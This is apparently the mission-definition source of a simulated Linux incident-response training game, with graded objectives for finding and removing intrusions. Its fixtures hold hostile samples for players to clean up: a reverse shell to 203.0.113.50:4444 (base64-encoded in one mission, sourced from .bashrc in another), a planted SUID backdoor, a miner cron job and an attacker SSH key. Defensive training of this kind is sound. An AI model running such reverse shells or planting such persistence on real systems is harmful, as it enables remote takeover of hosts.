    summary: 'Use sed to find a secret, replace it, and delete a debug block.',
    briefing: 'app.conf in your home has a database password, an API token, and a three-line trace block (lines 5 through 7). Print the password line without dumping the whole file, replace both secrets with REDACTED, and delete the trace block. Edit the file in place.',
    debrief: 'sed reads line by line. s/pat/repl/g replaces every match. -n prints nothing until p asks for a line, which is how you preview a secret without scrolling the whole file. -i writes the result back. An address range such as 5,7d deletes those lines. pat is a regular expression, so .* means the rest of the line.',
    ...scenario([
      f('/home/analyst/app.conf', 0o644, 1000, 1000, '# cfg\nDB_PASSWORD=supersecret\nAPI_TOKEN=abcd1234\nDEBUG=true\ntrace=1\ntrace=2\ntrace=3\nOK=1\n'),
    ]),
    objectives: [
      {
        id: 'print',
        text: 'Print only the password line with sed -n and p',
        hints: ['-n hides normal output. /PASSWORD/p prints matching lines.', "sed -n '/PASSWORD/p' app.conf"],
        explain: 'You saw DB_PASSWORD=supersecret and nothing else. That is the preview before you rewrite the file.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'sed' && i.argv.includes('-n') && i.stdout.includes('DB_PASSWORD=supersecret') && !i.stdout.includes('DEBUG')),
      },
      {
        id: 'replace',
        text: 'Replace the password and the API token with REDACTED, in place',
        hints: [
          's/pat/repl/g replaces the match. -i saves the file.',
          "sed -i 's/DB_PASSWORD=.*/DB_PASSWORD=REDACTED/g' app.conf and the same idea for API_TOKEN",
        ],
        explain: 'The secrets are gone. .* ate the old value, and -i wrote the line back instead of only printing it.',
        check: (s) => {
          const body = text(s, '/home/analyst/app.conf') || '';
          return body.includes('DB_PASSWORD=REDACTED') && body.includes('API_TOKEN=REDACTED') && !body.includes('supersecret') && !body.includes('abcd1234');
        },
      },
      {
        id: 'delete',
        text: 'Delete lines 5 through 7 of app.conf',
        hints: ['An address range and d delete lines. Count after the replacements: the trace block is still lines 5-7.', "sed -i '5,7d' app.conf"],
        explain: '5,7d dropped trace=1, trace=2, and trace=3. DEBUG and OK are still there. Addresses are line numbers in the file as it is now.',
        check: (s) => {
          const body = text(s, '/home/analyst/app.conf') || '';
          return !body.includes('trace=') && body.includes('DEBUG=true') && body.includes('OK=1');
        },
      },
    ],
  },
  {
    id: 'encoded-drop',
    title: 'Encoded Drop',
    tier: 'Hunter',
    xp: 150,
    summary: 'Decode a base64 payload and check it against a published hash.',
    briefing: 'An attacker left payload.b64 in your home. Decode it to /home/analyst/payload.txt. drop.bin is supposed to be a known-good file. SHA256SUMS sits beside it. Confirm the hash with sha256sum -c.',
    debrief: 'base64 is just an encoding, not encryption. Anyone can decode it. sha256sum -c reads lines of "hash  filename" and prints OK only when the bytes match. A mismatch means the file was swapped.',
    ...scenario([
      f('/home/analyst/payload.b64', 0o644, 1000, 1000, b64encode('bash -i >& /dev/tcp/203.0.113.50/4444\n') + '\n'),
      f('/home/analyst/drop.bin', 0o644, 1000, 1000, 'known-good package\n'),
      f('/home/analyst/SHA256SUMS', 0o644, 1000, 1000, sha256('known-good package\n') + '  drop.bin\n'),
    ]),
    objectives: [
      {
        id: 'decode',
        text: 'Decode payload.b64 into payload.txt and find the callback address',
        hints: ['base64 -d reads encoded text. Redirect the plain text into a new file.', 'base64 -d payload.b64 > payload.txt'],
        explain: 'The decoded text is a reverse shell aimed at 203.0.113.50. Encoding hid it from a casual cat of the original file.',
        check: (s) => (text(s, '/home/analyst/payload.txt') || '').includes('203.0.113.50'),
      },
      {
        id: 'hash',
        text: 'Check drop.bin against SHA256SUMS',
        hints: ['sha256sum -c LIST verifies every line.', 'sha256sum -c SHA256SUMS'],
        explain: 'OK means the bytes still match the published checksum. That is the check you run before you trust a tool you downloaded.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'sha256sum' && i.argv.includes('-c') && i.stdout.includes('OK')),
      },
    ],
  },
  {
    id: 'suid-hunt',
    title: 'SUID Hunt',
    tier: 'Hunter',
    xp: 160,
    summary: 'Find a binary that runs as root no matter who starts it.',
    briefing: 'SUID root programs run as root even when you start them. /usr/bin/passwd is supposed to be SUID. Hunt for a SUID file that is not the password tool, and delete it. Do not remove /usr/bin/passwd.',
    debrief: 'find -perm -4000 matches files with the SUID bit set. In ls -l that bit shows up as an s where the owner execute bit is: rwsr-xr-x. A SUID binary in /usr/local is a classic backdoor: whoever runs it becomes root. find does not hide dotfiles, so a leading dot will not save the attacker.',
    ...scenario([
      f('/usr/local/bin/.updater', 0o4755, 0, 0, '#!/bin/sh\necho pwned\n'),
    ]),
    objectives: [
      {
        id: 'find',
        text: 'Search for SUID files and spot the unexpected one',
        hints: [
          'find PATH -type f -perm -4000 lists regular files with the SUID bit.',
          'find /usr -type f -perm -4000',
        ],
        explain: '/usr/bin/passwd is legitimate. /usr/local/bin/.updater is not part of the system and is SUID root.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'find' && i.argv.includes('-perm') && i.stdout.includes('/usr/local/bin/.updater') && i.stdout.includes('/usr/bin/passwd')),
      },
      {
        id: 'remove',
        text: 'Delete the planted SUID binary and leave passwd alone',
        hints: ['Root owns the file, so rm needs sudo. Only delete the one under /usr/local.', 'sudo rm /usr/local/bin/.updater'],
        explain: 'The backdoor is gone. passwd is still SUID, which is what lets a normal user change their own password safely.',
        check: (s) => !peek(s, '/usr/local/bin/.updater') && modeOf(s, '/usr/bin/passwd') === 0o4755,
      },
    ],
  },
  {
    id: 'false-link',
    title: 'False Trail',
    tier: 'Hunter',
    xp: 150,
    summary: 'A command in the path is a symlink. Inspect it with stat and remove it.',
    briefing: '/usr/local/bin/backup is not the program it pretends to be. Use stat and find -type l to see where it points, then remove the link. Do not delete /tmp/evil.sh. That file is evidence.',
    debrief: 'Symbolic links are another name for a path. stat shows the link itself and its target. find -type l lists links without following them. rm removes the link, not the file it points at, which is why the payload in /tmp is still there.',
    ...scenario([
      f('/tmp/evil.sh', 0o755, 0, 0, '#!/bin/sh\necho pwned from the symlink\n'),
      link('/usr/local/bin/backup', '/tmp/evil.sh', 0, 0),
    ]),
    objectives: [
      {
        id: 'stat',
        text: 'stat the backup command and read its target',
        hints: ['stat prints the type and, for a link, the target.', 'stat /usr/local/bin/backup'],
        explain: 'The type is a symbolic link and the target is /tmp/evil.sh. Running backup would have run that script.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'stat' && i.stdout.includes('symbolic link') && i.stdout.includes('/tmp/evil.sh')),
      },
      {
        id: 'find',
        text: 'Find symbolic links under /usr/local',
        hints: ['-type l matches a link.', 'find /usr/local -type l'],
        explain: 'find -type l does not follow the link, so the planted name shows up even though the real file lives in /tmp.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'find' && i.argv.includes('-type') && i.argv.includes('l') && i.stdout.includes('/usr/local/bin/backup')),
      },
      {
        id: 'remove',
        text: 'Remove the link and leave /tmp/evil.sh in place',
        hints: ['The directory is root-owned, so rm needs sudo. rm deletes the link, not /tmp/evil.sh.', 'sudo rm /usr/local/bin/backup'],
        explain: 'backup is gone from /usr/local/bin. The evidence script is still in /tmp.',
        check: (s) => !peek(s, '/usr/local/bin/backup') && !!peek(s, '/tmp/evil.sh'),
      },
    ],
  },
  {
    id: 'rogue-process',
    title: 'Rogue Process',
    tier: 'Hunter',
    xp: 150,
    summary: 'A miner is running as root. Stop it.',
    briefing: 'The ticket says CPU is pegged. List processes, find the one that does not belong, and stop it. Pid 1 is init. Do not kill it.',
    debrief: 'ps lists processes: pid, state, user, and the command line. kill PID sends TERM. kill -9 is the harsher KILL. You can only signal a process you own, unless you are root. The miner was root, so sudo kill was required. Killing the process does not remove the cron job or binary that would start it again. That is the next kind of hunt.',
    ...scenario([], BASE_PROCS.concat([
      { pid: 1337, uid: 0, stat: 'R', cmd: '/tmp/.cache/xmrig --donate-level 1' },
    ])),
    objectives: [
      {
        id: 'ps',
        text: 'List processes and find the miner',
        hints: ['ps prints the process table.', 'ps'],
        explain: 'Pid 1337 is /tmp/.cache/xmrig running as root. The other rows are init, sshd, and your shell.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'ps' && i.stdout.includes('xmrig') && i.stdout.includes('1337')),
      },
      {
        id: 'kill',
        text: 'Stop pid 1337',
        hints: ['kill needs a pid. A root process needs sudo.', 'sudo kill 1337'],
        explain: 'The miner is gone from the process table. sudo was required because the process owner was root.',
        check: (s) => !s.procs.some((p) => p.pid === 1337) && s.procs.some((p) => p.pid === 1),
      },
    ],
  },
  {
    id: 'ioc-sweep',
    title: 'IOC Sweep',
    tier: 'Hunter',
    xp: 150,
    summary: 'Search every log for an IP and a hostname.',
    briefing: 'Threat intel dropped two indicators: IP 198.51.100.77 and hostname EvilHost. Read intel.txt, search all of /var/log, and save the matching lines to /home/analyst/iocs.txt. Use a recursive search and show line numbers. The hostname search should ignore case.',
    debrief: 'grep -r walks a directory. -n adds the line number, which is what you paste into a ticket. -i ignores case so EvilHost and evilhost both match. > writes the output to a file and >> adds more lines. A dot in a regex matches any character, so grep -F is the precise tool when the pattern is an IP.',
    ...scenario([
      f('/home/analyst/intel.txt', 0o644, 1000, 1000, 'Threat intel\nIndicator IP: 198.51.100.77\nHostname: EvilHost\nSave every matching log line to /home/analyst/iocs.txt\n'),
      d('/var/log/nginx', 0o755, 0, 0),
      f('/var/log/nginx/access.log', 0o644, 0, 0, [
        '10.0.0.8 - - [30/Nov/2026:03:01:00] "GET / HTTP/1.1" 200 12',
        '198.51.100.77 - - [30/Nov/2026:03:02:11] "GET /admin HTTP/1.1" 404 9',
        '10.0.0.8 - - [30/Nov/2026:03:03:00] "GET /health HTTP/1.1" 200 2',
        '',
      ].join('\n')),
      f('/var/log/syslog', 0o644, 0, 0, 'Nov 30 03:04:00 academy named[80]: query from 10.0.0.8\nNov 30 03:05:12 academy named[80]: unusual lookup EvilHost from 198.51.100.77\n'),
      f('/var/log/auth.log', 0o644, 0, 0, 'Nov 30 03:00:01 academy sshd[300]: Accepted password for analyst from 10.0.0.8 port 22 ssh2\n'),
    ]),
    objectives: [
      {
        id: 'ip',
        text: 'Recursively search /var/log for the IP and show line numbers',
        hints: [
          'grep -r walks directories. -n prints numbers.',
          'grep -r -n 198.51.100.77 /var/log',
        ],
        explain: 'The IP shows up in the nginx access log and in syslog. -r is what makes grep descend into /var/log/nginx instead of stopping at the directory.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'grep' && hasFlag(i.argv, 'r') && hasFlag(i.argv, 'n') && i.argv.includes('198.51.100.77') && i.stdout.includes('/var/log/nginx/access.log')),
      },
      {
        id: 'host',
        text: 'Search for the hostname without caring about case',
        hints: ['-i ignores case.', 'grep -r -i evilhost /var/log'],
        explain: 'The log says EvilHost. -i makes evilhost match it. Case-sensitive search would have missed the line.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'grep' && hasFlag(i.argv, 'i') && i.stdout.toLowerCase().includes('evilhost')),
      },
      {
        id: 'save',
        text: 'Save both matching paths into /home/analyst/iocs.txt',
        hints: [
          'Redirect grep with > for the first search and >> for the second.',
          'grep -r -n 198.51.100.77 /var/log > iocs.txt then append the hostname search with >> iocs.txt',
        ],
        explain: 'iocs.txt now holds the evidence: which file, which line, and the matching text. That is the note you attach to an incident.',
        check: (s) => {
          const body = text(s, '/home/analyst/iocs.txt') || '';
          return body.includes('/var/log/nginx/access.log') && body.includes('/var/log/syslog');
        },
      },
    ],
  },
  {
    id: 'ownership',
    title: 'Ownership',
    tier: 'Hunter',
    xp: 140,
    summary: 'Case files are owned by the wrong accounts.',
    briefing: 'The files in /srv/case should be owned by analyst:analyst. One belongs to root, the other to www-data. Only root can give a file away, so you will need sudo chown.',
    debrief: 'Every file has a user and a group. chown user:group path sets both. A normal user cannot chown, even for their own files, because that could give a file to someone else or escape a disk quota. sudo chown analyst:analyst file is the fix. ls -l shows the owner and group in the columns after the permission bits.',
    ...scenario([
      d('/srv/case', 0o755, 0, 0),
      f('/srv/case/report.txt', 0o644, 0, 0, 'Quarterly findings\n'),
      f('/srv/case/notes.txt', 0o644, 33, 33, 'Collected by the web user\n'),
    ]),
    objectives: [
      {
        id: 'look',
        text: 'Inspect owners with a long listing',
        hints: ['ls -l prints owner and group.', 'ls -l /srv/case'],
        explain: 'report.txt is root:root. notes.txt is www-data:www-data. The names come from /etc/passwd and the group list.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'ls' && hasFlag(i.argv, 'l') && i.stdout.includes('report.txt') && i.stdout.includes('www-data')),
      },
      {
        id: 'report',
        text: 'Give report.txt to analyst:analyst',
        hints: ['chown USER:GROUP path. You are not root.', 'sudo chown analyst:analyst /srv/case/report.txt'],
        explain: 'chown without sudo fails with Operation not permitted. With sudo, the file owner and group are both analyst.',
        check: (s) => {
          const node = peek(s, '/srv/case/report.txt');
          return !!node && node.uid === 1000 && node.gid === 1000;
        },
      },
      {
        id: 'notes',
        text: 'Give notes.txt to analyst:analyst',
        hints: ['The same chown command works for the second file. You can also pass both paths at once.', 'sudo chown analyst:analyst /srv/case/notes.txt'],
        explain: 'www-data is the account a web server uses. A case file left owned by that account is a sign the upload or the collector was the web user, not you.',
        check: (s) => {
          const node = peek(s, '/srv/case/notes.txt');
          return !!node && node.uid === 1000 && node.gid === 1000;
        },
      },
    ],
  },
  {
    id: 'compromised-home',
    title: 'Compromised Home',
    tier: 'Responder',
    xp: 170,
    summary: 'Your home directory is starting a payload and trusting an extra SSH key.',
    briefing: 'The analyst account was used by someone else. Clean three things. The bashrc should keep only this line: alias ll=\'ls -la\'. The authorized_keys file should keep only this line: ' + GOOD_KEY + '. Delete the payload script the bashrc was launching. You own these files.',
    debrief: 'Shell startup files and authorized_keys are persistence. .bashrc runs every time you log in, so a hidden source line re-infects you. authorized_keys is a list of public keys that may log in without a password. echo text > file replaces a file you are allowed to write. rm deletes the payload. None of this needs sudo when you own the files.',
    ...scenario([
      f('/home/analyst/.bashrc', 0o644, 1000, 1000, "# analyst config\nalias ll='ls -la'\n. /home/analyst/.config/.hidden/payload.sh\n"),
      d('/home/analyst/.config', 0o755, 1000, 1000),
      d('/home/analyst/.config/.hidden', 0o755, 1000, 1000),
      f('/home/analyst/.config/.hidden/payload.sh', 0o755, 1000, 1000, '#!/bin/sh\n# reverse shell left by an intruder\nbash -i >& /dev/tcp/203.0.113.50/4444 0>&1\n'),
      d('/home/analyst/.ssh', 0o700, 1000, 1000),
      f('/home/analyst/.ssh/authorized_keys', 0o644, 1000, 1000, GOOD_KEY + '\nssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBadKey attacker@unknown\n'),
    ]),
    objectives: [
      {
        id: 'reveal',
        text: 'Reveal the hidden names in your home directory',
        hints: ['ls -a shows dotfiles such as .bashrc and .ssh.', 'ls -a'],
        explain: '.bashrc runs at login. .ssh holds keys. .config is where the extra payload directory is hiding.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'ls' && hasFlag(i.argv, 'a') && i.stdout.includes('.bashrc')),
      },
      {
        id: 'payload',
        text: 'Delete the payload script',
        hints: ['Read .bashrc to learn the path, then rm it.', 'rm .config/.hidden/payload.sh'],
        explain: 'The script was a reverse shell aimed at 203.0.113.50. Deleting it stops that binary from existing. You still need to stop bashrc from calling it.',
        check: (s) => !peek(s, '/home/analyst/.config/.hidden/payload.sh'),
      },
      {
        id: 'bashrc',
        text: 'Remove the payload line from .bashrc and keep the alias',
        hints: [
          'echo can rewrite a file you own. One > replaces the whole file.',
          "echo \"alias ll='ls -la'\" > .bashrc",
        ],
        explain: 'A login will now only set the alias. The source line that launched the payload is gone.',
        check: (s) => {
          const body = text(s, '/home/analyst/.bashrc') || '';
          return body.includes("alias ll='ls -la'") && !body.includes('payload.sh');
        },
      },
      {
        id: 'keys',
        text: 'Leave only your own key in authorized_keys',
        hints: [
          'Rewrite the file so the attacker key is not in it. Keep the key from the briefing.',
          'echo "' + GOOD_KEY + '" > .ssh/authorized_keys',
        ],
        explain: 'SSH will accept a login from any public key listed in authorized_keys. The attacker key is gone. Yours remains.',
        check: (s) => {
          const body = text(s, '/home/analyst/.ssh/authorized_keys') || '';
          return body.includes('IGoodKey') && !body.includes('IBadKey');
        },
      },
    ],
  },
  {
    id: 'lock-sshd',
    title: 'Lock Root Login',
    tier: 'Responder',
    xp: 160,
    summary: 'Edit sshd_config in the lab editor and turn off root login.',
    briefing: 'Root can still SSH in. /etc/ssh/sshd_config is owned by root and contains PermitRootLogin yes. Open it with sudo nano (vi and vim open the same editor here), change that line to PermitRootLogin no, and save. Leave the other lines as they are.',
    debrief: 'nano is a small editor: you change the text, Save writes the file, and Exit leaves. On a phone the Save and Exit buttons do the same job as Ctrl-O and Ctrl-X. sudo nano is required because you do not own the file. PermitRootLogin no means sshd will refuse root even if the password is known.',
    ...scenario([
      d('/etc/ssh', 0o755, 0, 0),
      f('/etc/ssh/sshd_config', 0o644, 0, 0, '# academy sshd\nPort 22\nPermitRootLogin yes\nPasswordAuthentication yes\n'),
    ]),
    objectives: [
      {
        id: 'open',
        text: 'Open sshd_config in nano, vi, or vim',
        hints: ['The file is root-owned, so the editor needs sudo.', 'sudo nano /etc/ssh/sshd_config'],
        explain: 'nano is the simple editor: change the text and press Save. vi and vim are modal and have their own mission.',
        check: (s) => inv(s).some((i) => i.argv.includes('nano') || i.argv.includes('vi') || i.argv.includes('vim')),
      },
      {
        id: 'save',
        text: 'Save the file with PermitRootLogin no and without PermitRootLogin yes',
        hints: ['Change yes to no, then press Save. Exit without Save discards the edit.', 'The line should read PermitRootLogin no'],
        explain: 'The config on disk now refuses root SSH. PasswordAuthentication was left alone. Saving from the editor is what wrote the file, not a redirect.',
        check: (s) => {
          const body = text(s, '/etc/ssh/sshd_config') || '';
          return body.includes('PermitRootLogin no') && !body.includes('PermitRootLogin yes') && body.includes('Port 22');
        },
      },
    ],
  },
  {
    id: 'vi-gate',
    title: 'Modal Edit',
    tier: 'Responder',
    xp: 160,
    summary: 'Change a config in vi command mode and write it with :wq.',
    briefing: 'gate.conf in your home still says PermitRootLogin yes. Open it with vi or vim. You are in normal mode. Use :%s/yes/no/g to replace every yes, then :wq to write and quit. Esc leaves insert mode if you go there. The phone has Esc and : buttons.',
    debrief: 'vi starts in normal mode, where keys are commands. i, a, and o enter insert mode, and Esc returns. : opens the command line: :w writes, :q quits, :wq does both, and :%s/old/new/g replaces on every line. That substitute is how you fix a setting without retyping the file.',
    ...scenario([
      f('/home/analyst/gate.conf', 0o644, 1000, 1000, '# gate\nPermitRootLogin yes\nPasswordAuthentication yes\n'),
    ]),
    objectives: [
      {
        id: 'open',
        text: 'Open gate.conf in vi or vim',
        hints: ['vi file opens the modal editor.', 'vi gate.conf'],
        explain: 'Normal mode is the default. Nothing you type is inserted until you press i, a, A, I, or o.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'vi' || i.argv[0] === 'vim' || (i.argv[0] === 'sudo' && (i.argv.includes('vi') || i.argv.includes('vim')))),
      },
      {
        id: 'write',
        text: 'Replace yes with no and save with :wq',
        hints: [
          'From normal mode, type :%s/yes/no/g and press Enter, then :wq.',
          ':%s/yes/no/g replaces every yes. :wq writes the file and quits.',
        ],
        explain: ':%s walks every line. :wq is write and quit. The file on disk now refuses root login, and PasswordAuthentication was changed too because it also said yes.',
        check: (s) => {
          const body = text(s, '/home/analyst/gate.conf') || '';
          return body.includes('PermitRootLogin no') && !/yes/.test(body);
        },
      },
    ],
  },
  {
    id: 'nightowl',
    title: 'Capstone: Night Owl',
    tier: 'Responder',
    xp: 220,
    summary: 'A full intrusion: brute force, a miner, cron, a SUID helper, and a stolen deploy key.',
    briefing: 'You are on call. Deploy was brute-forced, a miner is running, and something keeps bringing it back. Do all of this: identify the attacking IP from /var/log/auth.log; stop the miner; remove its cron job and script; set /home/deploy/.ssh/id_rsa to mode 600; delete the unexpected SUID file but leave /usr/bin/passwd in place; remove /home/deploy/.ssh/authorized_keys (deploy will reinstall ' + DEPLOY_KEY + '); write a report at /home/analyst/report.txt that contains the attacking IP and the word contained. Root-owned objects need sudo.',
    debrief: 'Incident response is a checklist, not a single command. You identified the source IP, killed the running process, removed the two persistence mechanisms (cron and SUID), locked the private key, and cut off the extra SSH trust. The report file is the record another analyst can read. Real cases add forensics and a rebuild. The commands are the same ones you just practiced.',
    ...scenario([
      f('/home/analyst/briefing.txt', 0o644, 1000, 1000, 'Night Owl\nSee the mission card for the checklist. Evidence starts in /var/log/auth.log.\n'),
      f('/var/log/auth.log', 0o644, 0, 0, authLog({
        ip: '203.0.113.90',
        decoy: '198.51.100.40',
        user: 'deploy',
        from: '203.0.113.90',
      })),
      d('/etc/cron.d', 0o755, 0, 0),
      f('/etc/cron.d/nightowl', 0o644, 0, 0, '* * * * * root /tmp/.cache/miner\n'),
      d('/tmp/.cache', 0o755, 0, 0),
      f('/tmp/.cache/miner', 0o755, 0, 0, '#!/bin/sh\n# xmrig wrapper\n'),
      d('/home/deploy', 0o755, 1001, 1001),
      d('/home/deploy/.ssh', 0o700, 1001, 1001),
      f('/home/deploy/.ssh/id_rsa', 0o666, 1001, 1001, '-----BEGIN OPENSSH PRIVATE KEY-----\ndeploy-key\n-----END OPENSSH PRIVATE KEY-----\n'),
      f('/home/deploy/.ssh/authorized_keys', 0o644, 1001, 1001, DEPLOY_KEY + '\nssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAINightOwl attacker@night\n'),
      f('/usr/local/bin/.updater', 0o4755, 0, 0, '#!/bin/sh\necho pwned\n'),
    ], BASE_PROCS.concat([
      { pid: 2468, uid: 0, stat: 'R', cmd: '/tmp/.cache/miner --url pool.example' },
    ])),
    objectives: [
      {
        id: 'ip',
        text: 'Find the attacking IP in the auth log',
        hints: [
          'Failed password lines repeat the source address. One other address failed a single time.',
          'grep "Failed password" /var/log/auth.log',
        ],
        explain: '203.0.113.90 failed many times and then got an Accepted password for deploy. 198.51.100.40 was a single miss.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'grep' && i.stdout.includes('203.0.113.90') && i.stdout.includes('Failed password')),
      },
      {
        id: 'kill',
        text: 'Stop the miner process',
        hints: ['ps shows the command line. The miner is pid 2468 and it is root.', 'sudo kill 2468'],
        explain: 'Pid 2468 is no longer running. The cron job would start it again, so stopping the process is only the first step.',
        check: (s) => !s.procs.some((p) => p.pid === 2468),
      },
      {
        id: 'cron',
        text: 'Delete the nightowl cron job and the miner script',
        hints: [
          'Read /etc/cron.d/nightowl to see the script path.',
          'sudo rm /etc/cron.d/nightowl and sudo rm /tmp/.cache/miner',
        ],
        explain: 'The schedule and the script are both gone, so a reboot or the next minute will not bring the miner back.',
        check: (s) => !peek(s, '/etc/cron.d/nightowl') && !peek(s, '/tmp/.cache/miner'),
      },
      {
        id: 'key',
        text: 'Set the deploy private key to mode 600',
        hints: ['The key is /home/deploy/.ssh/id_rsa and deploy owns it. chmod needs sudo.', 'sudo chmod 600 /home/deploy/.ssh/id_rsa'],
        explain: 'The key was mode 666, so every account could read it. 600 locks it to the owner.',
        check: (s) => modeOf(s, '/home/deploy/.ssh/id_rsa') === 0o600,
      },
      {
        id: 'suid',
        text: 'Remove the planted SUID file and keep /usr/bin/passwd',
        hints: ['find /usr -type f -perm -4000 shows passwd and one more file.', 'sudo rm /usr/local/bin/.updater'],
        explain: '.updater was a SUID root shell helper under /usr/local/bin. passwd stays, because users still need a way to change passwords.',
        check: (s) => !peek(s, '/usr/local/bin/.updater') && modeOf(s, '/usr/bin/passwd') === 0o4755,
      },
      {
        id: 'keys',
        text: 'Remove the deploy authorized_keys file',
        hints: ['The directory is locked to deploy, so sudo rm the file.', 'sudo rm /home/deploy/.ssh/authorized_keys'],
        explain: 'The attacker key can no longer log in. Deploy will put their own public key back. The briefing kept a copy of that key.',
        check: (s) => !peek(s, '/home/deploy/.ssh/authorized_keys'),
      },
      {
        id: 'report',
        text: 'Write /home/analyst/report.txt with the IP and the word contained',
        hints: [
          'echo can write your own file. The IP is the one from the failed logins.',
          'echo "203.0.113.90 contained" > /home/analyst/report.txt',
        ],
        explain: 'The report is the handoff. It names the source and states that the host was contained.',
        check: (s) => {
          const body = text(s, '/home/analyst/report.txt') || '';
          return body.includes('203.0.113.90') && /contained/i.test(body);
        },
      },
    ],
  },
];

export const SANDBOX = {
  id: 'sandbox',
  title: 'Free Play',
  tier: 'Sandbox',
  xp: 0,
  summary: 'A quiet machine with sample files. Nothing is graded.',
  briefing: 'Same shell, no objectives. Try the commands, break things, and reset when you want a clean disk. Sample files live in ~/samples. There is also a hidden note.',
  debrief: '',
  ...scenario([
    f('/home/analyst/README.txt', 0o644, 1000, 1000, 'Free play.\nCommands: pwd ls cd cat less head tail touch mkdir rm cp mv echo grep find chmod chown whoami id sudo ps kill history clear man help file wc sort uniq cut nano vi vim sed awk tee export env\nPipes, $VAR, $(cmd), and > >> work. sudo is simulated and needs no password. echo hi | sudo tee file writes as root.\n'),
    d('/home/analyst/samples', 0o755, 1000, 1000),
    f('/home/analyst/samples/roster.csv', 0o644, 1000, 1000, 'ada,blue\ngrace,blue\nada,red\nlinus,green\n'),
    f('/home/analyst/samples/auth.log', 0o644, 1000, 1000, 'Failed password for root from 192.0.2.10 port 22 ssh2\nFailed password for root from 192.0.2.10 port 23 ssh2\nAccepted password for analyst from 192.0.2.20 port 22 ssh2\n'),
    f('/home/analyst/.hidden-tip', 0o644, 1000, 1000, 'You found the sandbox note. ls -a is a habit worth keeping.\n'),
  ]),
  objectives: [],
};

export function grade(mission, session) {
  return (mission.objectives || []).map((o) => ({
    id: o.id,
    text: o.text,
    explain: o.explain,
    hints: o.hints,
    done: !!o.check(session),
  }));
}

export { HINT_COST };
